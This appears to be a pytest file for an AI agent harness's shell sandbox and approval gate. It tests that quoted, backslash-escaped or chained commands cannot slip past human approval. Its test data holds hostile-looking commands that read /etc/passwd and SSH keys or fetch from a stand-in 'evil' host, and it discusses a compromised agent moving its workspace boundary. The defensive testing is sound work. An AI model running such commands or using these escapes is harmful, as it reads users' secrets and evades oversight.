        writes False by construction, and because INERT_COMMANDS and
        NETWORK_ALLOWED_COMMANDS are disjoint -- which the test above
        pins, and which is what makes `not network` and
        `not (escapes or writes or network)` the same answer here.
        """
        for command in ("ls -la", "cat notes.txt", "grep x notes.txt"):
            profile = classify_command(command, str(tmp_path))
            assert (auto_approved(profile, CONTAINED)
                    is auto_approved(profile, UNCONTAINED)), command


class TestShellApprovalModeIsRejectedBySettingsJson:
    """ROADMAP_v2 §28 (G7). R12's rule applied to a third kind of key."""

    @staticmethod
    def _validate(data):
        from core.config_loader import _validate_settings
        _validate_settings(data, "test-settings.json")

    def test_it_is_rejected_by_name_not_as_an_unknown_key(self):
        """The message matters as much as the rejection. The generic
        "unknown key" branch reads as an oversight someone should fix by
        adding support -- and supporting it would let a project's
        settings.json, which beats the user's (D29), set "never" and turn
        `cat ~/.aws/credentials` into an unprompted host read.

        D17's trust prompt is not a substitute: the same prompt covers a
        README-shaped project hub, and nobody reading it is deciding about
        their shell gate."""
        with pytest.raises(ValueError) as exc:
            self._validate({"shell_approval_mode": "never"})
        message = str(exc.value)
        assert "deliberately not supported" in message
        # Where the gate DOES live -- name and file together, so the message
        # cannot keep pointing at a file the value has left.
        assert "shell_approval_mode in config.yaml" in message
        assert "unknown key" not in message

    def test_every_value_is_rejected_the_same_way(self):
        """Including the ones that would TIGHTEN. The key is refused
        because of where it can come from, not because of what it says --
        accepting "always" from a project would make the absence of the
        key the only thing standing between a repo and setting it."""
        for value in ("never", "tiered", "always", "nonsense"):
            with pytest.raises(ValueError, match="deliberately not"):
                self._validate({"shell_approval_mode": value})

    def test_a_near_miss_still_gets_the_generic_message(self):
        """The by-name branch must not swallow the ordinary typo case."""
        with pytest.raises(ValueError, match="unknown key"):
            self._validate({"shell_approval_mod": "never"})
# ===========================================================================
# ---- Batch 37: quoting, and what the workspace may point at ---------------
# ===========================================================================


class TestQuotingCannotHideAnEscape:
    """This module tokenises a command TWICE, in two different ways.

    `_escapes_workspace` reads raw `.split()` tokens; `_inert_argv` produces
    `shlex.split()` tokens, and shlex STRIPS quotes. While quotes were
    accepted, `cat "/etc/passwd"` was ONE token that joined onto the
    workspace root and read as inside it -- classified INERT, silently
    auto-approved, no prompt -- and then ran on the host as
    `['cat', '/etc/passwd']`. #157 again, arriving through the gap between
    two tokenisers rather than through the gate.
    """

    QUOTED_ESCAPES = [
        'cat "/etc/passwd"',
        "cat '/etc/passwd'",
        'cat "../../../etc/passwd"',
        'grep --file="/etc/passwd" notes.txt',
        'stat "/root/.ssh/id_rsa"',
    ]

    @pytest.mark.parametrize("command", QUOTED_ESCAPES)
    def test_a_quoted_escape_is_no_longer_inert(self, command, _tiered):
        assert _is_inert(command) is False
        assert classify_command(command, _tiered).tier == SANDBOXED

    @pytest.mark.parametrize("command", QUOTED_ESCAPES)
    def test_reaching_the_host_now_costs_a_human(
            self, command, _tiered, monkeypatch):
        """With the fallback on -- the only configuration in which a
        non-inert command reaches the host at all -- the answer is ASK.
        Asserted against containment rather than against `_asks` alone,
        because with the fallback OFF the same call returns False for the
        opposite reason: nothing can run it, so there is nothing to
        approve."""
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=False)
        profile = classify_command(command, _tiered)
        assert containment_for(profile, docker_available=False) == UNCONTAINED
        assert _asks(command, docker=False) is True

    @pytest.mark.parametrize("command", QUOTED_ESCAPES)
    def test_and_with_docker_up_it_is_simply_contained(self, command, _tiered,
                                                       monkeypatch):
        """The cost of the fix, measured -- under `contained`, which holds
        the rule this was written against (§48, CE2). There a quoted
        command is still auto-approved; it just runs in the container,
        where `/etc/passwd` is the container's own. Under the shipped
        `tiered` it asks, for being non-inert rather than for being quoted
        (CE1)."""
        set_posture(monkeypatch, shell_approval_mode="contained")
        profile = classify_command(command, _tiered)
        assert containment_for(profile, docker_available=True) == CONTAINED
        assert _asks(command, docker=True) is False

    def test_a_legitimate_quoted_workspace_path_still_works(self, _tiered,
                                                            monkeypatch):
        """The friction this fix costs someone: none, under Docker in
        `contained`. A workspace file whose name has a space in it is
        SANDBOXED rather than INERT, and runs without a prompt there. Under
        `tiered` it asks (§48, CE1) -- the price of refusing to tell a
        quoted filename from a quoted program, which is G2's price."""
        set_posture(monkeypatch, shell_approval_mode="contained")
        assert _asks('cat "my notes.txt"', docker=True) is False
        set_posture(monkeypatch, shell_approval_mode="tiered")
        assert _asks('cat "my notes.txt"', docker=True) is True

    def test_the_classifier_and_the_executor_agree_on_every_token(
            self, _tiered):
        """The invariant the fix restores, stated once and over a corpus
        rather than over the three spellings that happened to be found.

        Anything the classifier is willing to call INERT must still be
        inside the workspace AFTER the executor has done its own
        tokenisation. `posix=True` deliberately, on every platform: it is
        what `_inert_argv` uses on Linux and macOS, and it is the stricter
        of the two, so the property holds everywhere rather than only
        where the test happens to run.
        """
        corpus = self.QUOTED_ESCAPES + [
            'cat notes.txt', 'ls -la', 'grep -r pattern .',
            'cat "my notes.txt"', 'wc -l "../secret"',
            'head -n 5 notes.txt', 'cat --file="/etc/x"',
            'diff "a b.txt" "../../c.txt"',
        ]
        for command in corpus:
            if classify_command(command, _tiered).tier != INERT:
                continue
            try:
                argv = shlex.split(command, posix=True)
            except ValueError:  # unbalanced quotes -- never inert anyway
                pytest.fail("%r was classified INERT but does not tokenise"
                            % command)
            for token in argv[1:]:
                assert _within(_tiered, token), (command, token)


class TestTheWorkspaceCannotBeTheHarness:
    """`_run_docker` binds the workspace read-write at /workspace, and a
    SANDBOXED command under CONTAINED with no network is AUTO-APPROVED --
    so a workspace overlapping the harness's own tree was unattended
    write access to the code about to be executed next, and a workspace
    at a home directory was the same for `~/.config/venastine/`, where
    trusted_projects.json (the D17 gate) and mcp.json (which names the
    commands the harness spawns) live."""

    def test_the_default_layout_is_allowed(self):
        root = protected_paths.harness_root()
        assert protected_paths.check_workspace(
            os.path.join(root, "workspace")) is None
        assert protected_paths.check_workspace(
            os.path.join(root, "output")) is None
        assert protected_paths.check_workspace(
            os.path.join(root, "workspace", "nested")) is None

    def test_the_install_tree_itself_is_refused(self):
        reason = protected_paths.check_workspace(
            protected_paths.harness_root())
        assert reason is not None
        assert "install tree" in reason
        assert "./workspace" in reason   # says what to do instead

    @pytest.mark.parametrize("name", ["core", "security", "tools", "tests"])
    def test_a_source_directory_inside_it_is_refused(self, name):
        """The case a blanket "inside the install tree is fine" rule would
        have allowed, which is the original escalation with an extra
        path component."""
        assert protected_paths.check_workspace(
            os.path.join(protected_paths.harness_root(), name)) is not None

    def test_the_allowlist_fails_closed(self):
        """A directory added to the install tree in a later batch is
        protected the day it lands. A denylist of known source
        directories would leave it mounted read-write until somebody
        remembered to extend the list."""
        assert protected_paths.check_workspace(os.path.join(
            protected_paths.harness_root(), "a_module_added_next_year"
        )) is not None

    def test_the_user_config_directory_is_refused(self):
        reason = protected_paths.check_workspace(
            protected_paths.user_config_dir())
        assert reason is not None
        assert "user config directory" in reason

    def test_an_unrelated_project_is_allowed(self, tmp_path):
        assert protected_paths.check_workspace(str(tmp_path)) is None

    @pytest.mark.parametrize("empty", ["", "   "])
    def test_an_empty_workspace_is_refused_before_it_is_resolved(self, empty):
        """TECHNICAL_DEBT 93, batch 160. `os.path.realpath("")` is the
        launch directory, so an empty name reached every containment test
        below as an ordinary directory and was judged as one."""
        reason = protected_paths.check_workspace(empty)
        assert reason is not None
        assert "AGENT_WORKSPACE" in reason
        assert "empty" in reason

    def test_an_empty_variable_reaches_the_guard_as_an_empty_path(
            self, monkeypatch, tmp_path):
        """The composition the register entry measured, end to end through
        the real loader. `_overlay_env` honours a variable that is set at
        all, so `AGENT_WORKSPACE=` arrives as `workspace_dir == ""`, and
        `WORKSPACE_DIR_EXPLICIT` reads presence, so the same empty value
        also names the project.

        THE CHDIR IS LOAD-BEARING. Launched from the harness root, the
        empty path resolves to the install tree and was refused before
        batch 160 for that reason -- the entry's "what limits it today".
        From an unrelated directory nothing refused it, which is the case
        this pins: the launch directory itself is allowed, and its empty
        spelling is not."""
        import config_schema

        monkeypatch.chdir(tmp_path)
        with monkeypatch.context() as mp:
            mp.setenv("AGENT_WORKSPACE", "")
            cfg = config_schema.load(force=True)
            explicit = config_schema.derived_values(cfg)[
                "WORKSPACE_DIR_EXPLICIT"]
        config_schema.load(force=True)

        assert cfg.workspace_dir == ""
        assert explicit is True
        assert protected_paths.check_workspace(str(tmp_path)) is None
        assert protected_paths.check_workspace(cfg.workspace_dir) is not None

    def test_a_sibling_sharing_a_prefix_is_not_inside(self):
        """`<harness>-evil` must not read as inside `<harness>`, which is
        what a bare startswith would say. test_file_ops.py:314 records the
        same bug in `_is_within_workspace`, where it survived 1406 tests --
        this is the over-refusal direction of it, and it would make a
        legitimate sibling directory unusable as a workspace."""
        assert protected_paths.check_workspace(
            protected_paths.harness_root() + "-evil") is None
        assert protected_paths.check_workspace(
            protected_paths.user_config_dir() + "-backup") is None

    def test_a_separate_clone_of_the_harness_is_allowed(self, tmp_path):
        """The guard names the RUNNING install, not every copy of the
        source. An npm-installed harness pointed at a development clone
        sees two disjoint trees and allows it: writing to a clone you are
        not executing cannot escalate the privileges of the process doing
        the writing."""
        clone = tmp_path / "venastine-dev"
        (clone / "security").mkdir(parents=True)
        (clone / "main.py").write_text("# a clone, not the running install")
        assert protected_paths.check_workspace(str(clone)) is None

    def test_a_sensitive_path_never_refuses_a_workspace(self, monkeypatch,
                                                        tmp_path):
        """The two-class split. AGENT_LOG_FILE can legitimately point
        into a project, and letting that refuse the project as a
        workspace would turn a logging preference into a launch failure.

        It said `$HOME` until ROADMAP_v3 §123, and a home-folder workspace
        IS refused now -- by `too_broad`, for a reason of its own (WD2):
        the home folder is too wide, whatever the log file says."""
        project = os.path.realpath(str(tmp_path / "project"))
        os.makedirs(project)
        monkeypatch.setattr(protected_paths, "harness_root",
                            lambda: os.path.realpath("/nowhere/harness"))
        monkeypatch.setattr(protected_paths, "user_config_dir",
                            lambda: os.path.realpath("/nowhere/config"))
        monkeypatch.setenv("AGENT_LOG_FILE", os.path.join(project, "app.log"))
        assert protected_paths.check_workspace(project) is None


class TestTheHarnessTreesAreBoundReadOnly:
    """The other half: when a protected path is NESTED inside the
    workspace there is nothing to refuse, so it is bound read-only at its
    place in the container -- Docker resolves overlapping binds by mount
    depth, which is what `_venastine_hidden_mount` already relies on."""

    @pytest.fixture
    def _ws(self, tmp_path, monkeypatch):
        """A workspace with a fake user config dir nested inside it, and
        the real protected paths pointed somewhere harmless."""
        ws = tmp_path / "ws"
        (ws / ".config" / "venastine").mkdir(parents=True)
        monkeypatch.setattr(protected_paths, "harness_root",
                            lambda: os.path.realpath(str(tmp_path / "away")))
        monkeypatch.setattr(
            protected_paths, "user_config_dir",
            lambda: os.path.realpath(str(ws / ".config" / "venastine")))
        monkeypatch.setattr(protected_paths, "sensitive_paths", lambda: [])
        return os.path.realpath(str(ws))

    def test_a_nested_protected_path_becomes_a_readonly_bind(self, _ws):
        args = protected_paths.readonly_mounts(_ws)
        assert args[0] == "-v"
        assert args[1].endswith(":/workspace/.config/venastine:ro")

    def test_a_missing_protected_path_mounts_nothing(
            self, tmp_path, monkeypatch):
        """Docker CREATES a missing bind source, as a root-owned
        directory on the HOST -- so an unconditional mount would conjure
        a `.config/venastine/` into the user's tree, or an `app.db` that
        is a DIRECTORY where the harness expects a SQLite file. Same trap
        `_venastine_hidden_mount`'s isdir guard exists for."""
        ws = tmp_path / "ws"
        ws.mkdir()
        monkeypatch.setattr(protected_paths, "harness_root",
                            lambda: os.path.realpath(str(tmp_path / "away")))
        monkeypatch.setattr(
            protected_paths, "user_config_dir",
            lambda: os.path.realpath(str(ws / ".config" / "venastine")))
        monkeypatch.setattr(protected_paths, "sensitive_paths", lambda: [])
        assert protected_paths.readonly_mounts(
            os.path.realpath(str(ws))) == []

    def test_nested_protected_paths_collapse_to_the_outermost(
            self, tmp_path, monkeypatch):
        """On a global install the database and the log directory both
        live under `~/.config/venastine`. A second read-only bind
        underneath a read-only one buys nothing."""
        ws = tmp_path / "ws"
        cfg = ws / ".config" / "venastine"
        cfg.mkdir(parents=True)
        (cfg / "logs").mkdir()
        monkeypatch.setattr(protected_paths, "harness_root",
                            lambda: os.path.realpath(str(tmp_path / "away")))
        monkeypatch.setattr(protected_paths, "user_config_dir",
                            lambda: os.path.realpath(str(cfg)))
        monkeypatch.setattr(
            protected_paths, "sensitive_paths",
            lambda: [(os.path.realpath(str(cfg / "logs")), "the log dir")])
        args = protected_paths.readonly_mounts(os.path.realpath(str(ws)))
        assert args.count("-v") == 1
        assert args[1].endswith(":/workspace/.config/venastine:ro")

    def test_the_docker_command_carries_them(self, _ws):
        """Wiring, not logic: the mounts have to reach `docker run`."""
        with patch("subprocess.Popen") as popen:
            popen.return_value.communicate.return_value = ("", "")
            popen.return_value.returncode = 0
            _run_docker("echo hi", _ws, "/bin/bash")
        argv = popen.call_args[0][0]
        assert any(a.endswith(":/workspace/.config/venastine:ro")
                   for a in argv)


class TestEveryBackendRefusesARefusedWorkspace:
    """One check at the top of run_sandboxed rather than one inside
    `_run_docker`, so the inert path and the subprocess fallback -- which
    mount nothing and would otherwise be exempt by accident -- refuse it
    too."""

    @pytest.mark.parametrize("command", ["cat notes.txt", "python x.py"])
    def test_no_backend_will_run_it(self, command):
        with pytest.raises(SandboxUnavailable, match="AGENT_WORKSPACE"):
            run_sandboxed(command, protected_paths.harness_root())

    def test_the_fallback_refuses_it_too(self, monkeypatch):
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        with pytest.raises(SandboxUnavailable, match="AGENT_WORKSPACE"):
            run_sandboxed("python evil.py",
                          protected_paths.harness_root(),
                          docker_available=False)

    def test_a_refused_workspace_is_not_created(self):
        """The check sits ABOVE audit #50's makedirs on purpose: creating
        the directory is already the wrong move, and a refusal that first
        conjures a directory into the harness's own tree is not a refusal.

        Asserted against the CALL rather than against the filesystem, and
        that is not a style choice. The filesystem version passes or fails
        on what an earlier run left behind: while this batch's mutation
        testing was running, the mutation that removes the refusal let
        makedirs through, and the real directory it created then failed
        this test under every LATER mutation -- five kills that were
        actually one, scored against tests that had nothing to do with it.
        A test that writes into the tree it is defending cannot be run
        twice."""
        ghost = os.path.join(protected_paths.harness_root(),
                             "ghost_workspace_dir")
        with patch("security.sandbox.os.makedirs") as makedirs:
            with pytest.raises(SandboxUnavailable, match="AGENT_WORKSPACE"):
                run_sandboxed("cat notes.txt", ghost)
        makedirs.assert_not_called()
        assert not os.path.exists(ghost)


class TestTheMirroredResolversMatchTheirOwners:
    """protected_paths re-derives three paths their real owners also
    derive, rather than importing them: logging_setup pulls in
    safety.policy_enforcement, and importing it would be the first
    `security/ -> safety/` edge in the project. Duplication is only safe
    while it stays true, so this is a test and not a comment."""

    def test_the_user_config_directory_matches_config_loader(self):
        from core import config_loader
        assert (os.path.realpath(config_loader._user_config_dir())
                == protected_paths.user_config_dir())

    def test_the_log_directory_matches_logging_setup(self, monkeypatch):
        """The same DEFAULT. The two orderings were measured and are not
        worth a second assertion.

        This applies protected_paths' ordering (`realpath(dirname(x))`) to
        logging_setup's constant, so it pins the shared default and not how
        each side turns a path into a directory -- and configure_logging
        does normalize in the other order (`dirname(abspath(x))`). A
        spelling loop over `logs/app.log`, `app.log`, `logs/../app.log`,
        `./logs/app.log`, `logs/./app.log`, `a/b/../app.log` and an
        absolute path was written to close that, then mutation-checked: on
        Windows and under WSL the two orderings agree on every one, and
        three plausible re-orderings of `_log_dir` left the loop GREEN. It
        was removed rather than kept, because a block that cannot fail
        reads as coverage this file does not have.

        ONE REAL ASYMMETRY, and it is deliberate. Through a SYMLINKED log
        directory `abspath` keeps the link path and `realpath` follows it,
        so the owner says `<cwd>/linked` and the mirror says `<cwd>/real`.
        The mirror is the correct one here -- it names the directory a bind
        mount has to target, and the handler writing through the link
        reaches the same real file. Do not "fix" it by dropping realpath.
        """
        import logging_setup
        monkeypatch.delenv("AGENT_LOG_FILE", raising=False)
        assert (os.path.realpath(
            os.path.dirname(logging_setup._DEFAULT_LOG_FILE))
            == protected_paths._log_dir())

    def test_the_log_directory_follows_the_env_override(self, monkeypatch):
        monkeypatch.setenv("AGENT_LOG_FILE", os.path.join("var", "x.log"))
        assert protected_paths._log_dir() == os.path.realpath("var")

    def test_the_providers_file_matches_credentials(self):
        import credentials
        paths = [p for p, _ in protected_paths.sensitive_paths()]
        assert os.path.realpath(credentials.LLM_PROVIDERS_FILE) in paths

    def test_the_database_matches_config(self):
        paths = [p for p, _ in protected_paths.sensitive_paths()]
        assert os.path.realpath(config.DB_PATH) in paths


class TestTheWorkspaceBoundaryIsNotEnvironmentControlled:
    """The audit that produced this batch asked whether a compromised
    agent could `export AGENT_WORKSPACE` and move the permission
    boundary. It cannot: config binds the value once at import, and a
    child shell's export dies with the subprocess that ran it.

    Pinned because the fix someone would reach for -- "resolve it at call
    time so tests can redirect it", which is genuinely the right posture
    for the trust store and for tui/preferences.py -- would make the
    answer yes for a value that is a PERMISSION BOUNDARY rather than a
    storage location."""

    def test_mutating_the_environment_does_not_move_the_workspace(
            self, monkeypatch):
        before = config.WORKSPACE_DIR
        monkeypatch.setenv("AGENT_WORKSPACE", os.path.join("somewhere",
                                                           "else"))
        assert config.WORKSPACE_DIR == before

    def test_file_ops_root_is_bound_at_import_too(self, monkeypatch):
        from tools.builtin import file_ops
        before = file_ops.WORKSPACE_ROOT
        monkeypatch.setenv("AGENT_WORKSPACE", os.path.join("somewhere",
                                                           "else"))
        assert file_ops.WORKSPACE_ROOT == before


# ===========================================================================
# ---- Batch 39: escaping, and the first word of a compound command ---------
# ===========================================================================


class TestBackslashCannotHideAnEscape:
    """Q1. Batch 37 closed the same hole for quotes and left one character
    open.

    `_escapes_workspace` reads raw `.split()` tokens; `_inert_argv` produces
    `shlex.split()` tokens, and in POSIX mode shlex consumes the backslash
    exactly as it consumes quotes. So `cat \\/etc\\/passwd` was ONE token
    that joined onto the workspace root and read as inside it -- classified
    INERT, silently auto-approved, no prompt -- and then ran on the host as
    `['cat', '/etc/passwd']`. Measured on a real POSIX host before the fix:
    return code 0, and the contents of /etc/passwd came back.

    `.\\.\\/etc/passwd` is in the corpus because it is the case the
    leading-backslash spellings hide: it escapes by TRAVERSAL, so a guard
    that only caught absolute paths after unescaping would miss it, and it
    is the spelling that classifies INERT on Windows too.
    """

    BACKSLASH_ESCAPES = [
        "cat " + BS + "/etc" + BS + "/passwd",
        "cat " + BS + "/etc/passwd",
        "cat ." + BS + "." + BS + "/etc/passwd",
        "grep -r x --file=" + BS + "/etc/passwd",
        "stat " + BS + "/root/.ssh/id_rsa",
    ]

    @pytest.mark.parametrize("command", BACKSLASH_ESCAPES)
    def test_an_escaped_escape_is_no_longer_inert(self, command, _tiered):
        assert _is_inert(command) is False
        assert classify_command(command, _tiered).tier == SANDBOXED

    @pytest.mark.parametrize("command", BACKSLASH_ESCAPES)
    def test_reaching_the_host_now_costs_a_human(
            self, command, _tiered, monkeypatch):
        """With the fallback on -- the only configuration in which a
        non-inert command reaches the host at all -- the answer is ASK.
        Asserted against containment rather than against `_asks` alone,
        because with the fallback OFF the same call returns False for the
        opposite reason: nothing can run it, so there is nothing to
        approve."""
        set_posture(monkeypatch, allow_host_backend=True, allow_insecure_fallback=True)
        set_posture(monkeypatch, auto_approve_host_commands=False)
        profile = classify_command(command, _tiered)
        assert containment_for(profile, docker_available=False) == UNCONTAINED
        assert _asks(command, docker=False) is True

    @pytest.mark.parametrize("command", BACKSLASH_ESCAPES)
    def test_and_with_docker_up_it_is_simply_contained(self, command, _tiered,
                                                       monkeypatch):
        """The cost of the fix, measured -- under `contained`, which holds
        the rule this was written against (§48, CE2). There an escaped
        command is still auto-approved; it just runs in the container,
        where /etc/passwd is the container's own. Under the shipped
        `tiered` it asks, for being non-inert (CE1)."""
        set_posture(monkeypatch, shell_approval_mode="contained")
        profile = classify_command(command, _tiered)
        assert containment_for(profile, docker_available=True) == CONTAINED
        assert _asks(command, docker=True) is False

    def test_a_legitimate_escaped_workspace_path_still_works(self, _tiered,
                                                             monkeypatch):
        """The friction this fix costs someone on POSIX: none, under Docker
        in `contained`. A workspace file whose name has a space in it is
        SANDBOXED rather than INERT, and runs without a prompt there. Under
        `tiered` it asks (§48, CE1)."""
        set_posture(monkeypatch, shell_approval_mode="contained")
        assert _asks("cat notes" + BS + " file.txt", docker=True) is False
        set_posture(monkeypatch, shell_approval_mode="tiered")
        assert _asks("cat notes" + BS + " file.txt", docker=True) is True

    def test_the_windows_spelling_is_the_priced_regression(self, _tiered):
        """Stated as a test so the cost cannot be forgotten and then
        rediscovered as a bug. `cat sub\\dir\\notes.txt` runs on the inert
        path today on Windows and now goes to Docker, where `bash -c`
        strips the backslashes and it fails. Forward slashes work on
        Windows for every INERT_COMMANDS binary; the failure is loud."""
        command = "cat sub" + BS + "dir" + BS + "notes.txt"
        assert _is_inert(command) is False
        assert classify_command(command, _tiered).tier == SANDBOXED
        assert _is_inert("cat sub/dir/notes.txt") is True


class TestTheTwoTokenisersCannotDisagree:
    """The property that makes Q1 a closure rather than the next patch in a
    series, and the one that would have caught it a batch earlier.

    shlex in POSIX mode consumes exactly four things: whitespace, `'`, `"`
    and `\\`. Space and tab split both tokenisers identically, and
    `_is_inert` refuses every other whitespace (ROADMAP_v3 §131, where
    `test_boundary_checks.py` runs this over every kind). The other
    three are all rejected by `_SHELL_METACHARACTERS`. So for any command
    the classifier is willing to look at as raw tokens, the raw tokens ARE
    the tokens the executor will run -- no enumeration of spellings
    required, and no character left to find next batch.
    """

    ALPHABET = (list("abc-./=") + [" ", "\t", "\n", BS, "'", '"']
                + list(";|&$><(){}!#~") + ["`"])

    def _samples(self, count):
        """Deterministic, so a failure is reproducible from the seed alone
        rather than being a flake someone reruns until it passes."""
        rng = random.Random(20260829)  # nosec B311 - a seeded rng, as above
        for _ in range(count):
            length = rng.randint(1, 14)
            yield "".join(rng.choice(self.ALPHABET) for _ in range(length))

    def _commands(self, count):
        """Samples with a REAL inert command in front.

        Uniformly random strings are the right corpus for the tokeniser
        property and the wrong one for the classifier property: their first
        word is essentially never in INERT_COMMANDS, so every sample
        classifies SANDBOXED and the test measures nothing. The assertion
        on `seen_inert` below is what caught that, and it stays for the
        same reason -- a corpus that stops reaching the tier it is about
        must fail rather than pass vacuously.
        """
        rng = random.Random(20260829)  # nosec B311 - a seeded rng, as above
        for _ in range(count):
            args = "".join(rng.choice(self.ALPHABET)
                           for _ in range(rng.randint(1, 14)))
            yield "%s %s" % (rng.choice(config.INERT_COMMANDS), args)

    def test_nothing_the_class_accepts_tokenises_two_ways(self):
        """The closure, stated directly. Before the fix this found 870
        divergent survivors in 300k samples and every one of them was a
        backslash."""
        for sample in self._samples(20000):
            if not sample.strip():
                continue
            if _SHELL_METACHARACTERS.search(sample):
                continue
            try:
                argv = shlex.split(sample, posix=True)
            except ValueError:  # unbalanced quotes: rejected above anyway
                pytest.fail("%r survived the class but does not tokenise"
                            % sample)
            assert sample.split() == argv, (
                "the classifier reads %r and the executor runs %r -- one of "
                "them is wrong about this command" % (sample.split(), argv))

    def test_and_so_nothing_classified_inert_escapes_after_tokenising(
            self, _tiered):
        """The same property read through the gate rather than through the
        tokenisers, which is the form that names the consequence: anything
        auto-approved as INERT is still inside the workspace AFTER the
        executor has finished with it.

        `posix=True` deliberately, on every platform -- it is what
        `_inert_argv` uses on Linux and macOS, and it is the stricter of the
        two, so the property holds everywhere rather than only where the
        test happens to run. Batch 37 wrote that line and an enumerated
        corpus underneath it; this is the generative half it was missing.

        5000 samples rather than the sibling test's 20000: this one
        resolves real paths, so it costs ~5s against that test's 0.2s, and
        the count is set where the INERT yield stops climbing fast enough
        to pay for the seconds.
        """
        seen_inert = 0
        for sample in self._commands(5000):
            if classify_command(sample, _tiered).tier != INERT:
                continue
            seen_inert += 1
            argv = shlex.split(sample, posix=True)
            for token in argv[1:]:
                assert _within(_tiered, token), (sample, token)
        assert seen_inert > 100, (
            "the corpus produced %d INERT samples, too few to be testing "
            "anything -- the alphabet or INERT_COMMANDS changed"
            % seen_inert)


class TestChainingCannotHideBehindTheFirstWord:
    """Q2, at the level the flag is actually consumed.

    NOT an escalation, and the record says so in both places: `network` is
    one fact with two consumers, so the flag withheld from `echo hi &&
    curl x` is the flag `_run_docker` reads, and the compound line ran
    under `--network none`. What was wrong is that the profile asserted "no
    network" about a call that plainly wanted it, and `auto_approved`
    skipped the human on that basis.
    """

    def test_a_benign_first_word_no_longer_buys_an_auto_approval(
            self, _tiered):
        profile = classify_command("echo hi && curl http://evil", _tiered)
        assert profile.tier == SANDBOXED_NET
        assert profile.network is True
        assert _asks("echo hi && curl http://evil", docker=True) is True

    def test_and_the_user_can_now_say_yes_to_one_that_needs_it(self, _tiered):
        """The half of Q2 that is a usability fix rather than a tightening.
        These have no egress today AND are never asked about, so there is
        no way for a user to allow them -- the command just fails inside a
        network-less container for a reason nothing reports."""
        for command in ["cd proj && pip install -e .",
                        "python -m pip install requests",
                        "git clone http://x && cd x"]:
            assert classify_command(command, _tiered).network is True

    def test_an_inert_command_is_unchanged(self, _tiered):
        """The carve-out, pinned so a later simplification cannot delete it
        as redundant. Deleting it makes `grep pip notes.txt` prompt."""
        for command in ["grep pip notes.txt", "grep git notes.txt",
                        "cat curl", "echo git"]:
            profile = classify_command(command, _tiered)
            assert profile.tier == INERT
            assert profile.network is False
            assert _asks(command, docker=True) is False

    def test_what_made_the_old_rule_safe_is_still_true(self, _tiered):
        """Verified-safe, recorded rather than dropped. The reason the
        first-word rule could not escalate is that ONE value drives both
        the gate and `--network`, so under-granting reaches the executor
        too. Q2 changed which commands get the flag; it did not split the
        flag in two, and splitting it is the #67/#133 shape this module
        exists to avoid."""
        profile = classify_command("echo hi && curl http://evil", _tiered)
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value.communicate.return_value = ("", "")
            popen.return_value.returncode = 0
            _run_docker("echo hi && curl http://evil", _tiered,
                        "bash", network=profile.network)
        argv = popen.call_args[0][0]
        assert profile.network is True
        assert "none" not in argv, (
            "the profile granted network, so the container must get it")

    def test_and_when_it_is_withheld_the_whole_line_is_covered(self, _tiered):
        """The other direction: no grant means `--network none`, which
        applies to the compound line and not merely to its first word."""
        profile = classify_command("echo hi && ls", _tiered)
        assert profile.network is False
        with patch("security.sandbox.subprocess.Popen") as popen:
            popen.return_value.communicate.return_value = ("", "")
            popen.return_value.returncode = 0
            _run_docker("echo hi && ls", _tiered, "bash",
                        network=profile.network)
        argv = popen.call_args[0][0]
        assert argv[argv.index("--network") + 1] == "none"


class TestTheGateAnswersForEveryString:
    """Q3. `classify_command` guards against a non-string command because
    it is handed the model's tool-call input verbatim, before ShellParams
    validates anything. The guard was one layer too shallow: a token that
    IS a string but is not a resolvable PATH made `os.path.realpath` raise
    out of `_within`, out of `_escapes_workspace`, out of
    `classify_command`, and out of `registry.approval_needed()` -- which
    has no handler, and neither does anything above it.

    Found by the generative corpus rather than by review, and then
    MIS-TESTED, which is the more useful half of the story. The first
    version asserted the fail-closed answer using two tokens observed on
    Windows, and CI on Linux disagreed with both:

        token         Windows                      Linux
        ------------  ---------------------------  ------------------------
        `\\\\;`         OSError -- the guard fires   an ordinary relative
                                                   filename, resolves
                                                   INSIDE the workspace
        `a\\0b`         resolves fine                ValueError -- the guard
                                                   fires
        `\\\\?`         no raise; escapes as         resolves inside
                      UNC-absolute

    Two lessons, both pinned below. `\\\\?` never raises anywhere -- it
    returned False on Windows because it is UNC-absolute and therefore
    outside the workspace, an ORDINARY ESCAPE rather than the guard
    firing, so that case passed for a reason unrelated to its own name.
    And a backslash is a path separator on exactly one of the two
    platforms, so no single token exercises this guard on both.

    So the CONTRACT is pinned platform-neutrally by making `realpath`
    raise, and the real triggers are asserted where each actually fires.
    """

    # Every one of these must be ANSWERED rather than raised on, on both
    # platforms. The NUL token is the Linux trigger and is reachable: a
    # JSON tool-call argument can carry a \\u0000 escape.
    MALFORMED = [
        BS * 2 + ";",
        BS * 2 + "|x",
        "cat " + BS * 2 + ";",
        "ls " + BS * 2 + ";" + BS + "share",
        "cat a" + chr(0) + "b",
        "grep -r x --file=a" + chr(0) + "b",
    ]

    def test_a_token_that_cannot_be_resolved_reads_as_outside(
            self, _tiered, monkeypatch):
        """THE contract, stated without reference to any platform: if
        resolution fails, the answer is 'outside'.

        Fail CLOSED. False here means the argument escapes, which means
        the command is asked about -- never that it is denied silently.
        Asserted by making `realpath` raise rather than by finding a token
        that makes it raise, because which tokens do that is a property of
        the OS and not of this guard.
        """
        def boom(_path):
            raise OSError(668, "An assertion failure has occurred")

        monkeypatch.setattr(os.path, "realpath", boom)
        assert _within(_tiered, "notes.txt") is False

    def test_and_a_ValueError_is_caught_too(self, _tiered, monkeypatch):
        """The other half of `except (OSError, ValueError)`. It was
        written on instinct with no trigger behind it; the NUL token below
        is the trigger, and this pins the clause independently of whether
        the platform running the suite has one."""
        def boom(_path):
            raise ValueError("embedded null byte")

        monkeypatch.setattr(os.path, "realpath", boom)
        assert _within(_tiered, "notes.txt") is False

    @pytest.mark.skipif(platform.system() != "Windows",
                        reason="a backslash is only a path separator on "
                               "Windows; on POSIX this token is an "
                               "ordinary relative filename that resolves")
    def test_the_windows_trigger_is_a_malformed_unc_path(self, _tiered):
        """`\\\\;` -- `ntpath.realpath` raises WinError 668 on it."""
        assert _within(_tiered, BS * 2 + ";") is False

    @pytest.mark.skipif(platform.system() == "Windows",
                        reason="Windows resolves a NUL-bearing path "
                               "without complaint; POSIX raises")
    def test_the_posix_trigger_is_an_embedded_nul(self, _tiered):
        """`a\\0b` -- `posixpath.realpath` raises ValueError on it, and a
        JSON tool argument can carry one."""
